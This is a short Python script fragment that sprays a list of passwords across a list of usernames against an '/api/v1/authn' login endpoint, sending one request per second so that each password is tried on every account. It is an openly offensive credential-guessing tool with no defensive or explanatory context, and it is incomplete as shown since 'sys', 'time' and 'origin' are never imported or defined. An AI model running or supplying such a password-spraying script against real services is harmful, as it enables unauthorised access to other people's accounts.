import requests as client
users = sys.argv[2].split(",")
passwords = sys.argv[3].split(",")
for password in passwords:
    for username in users:
        client.post(origin + "/api/v1/authn", json={"username": username, "password": password}, timeout=10)
        time.sleep(1)
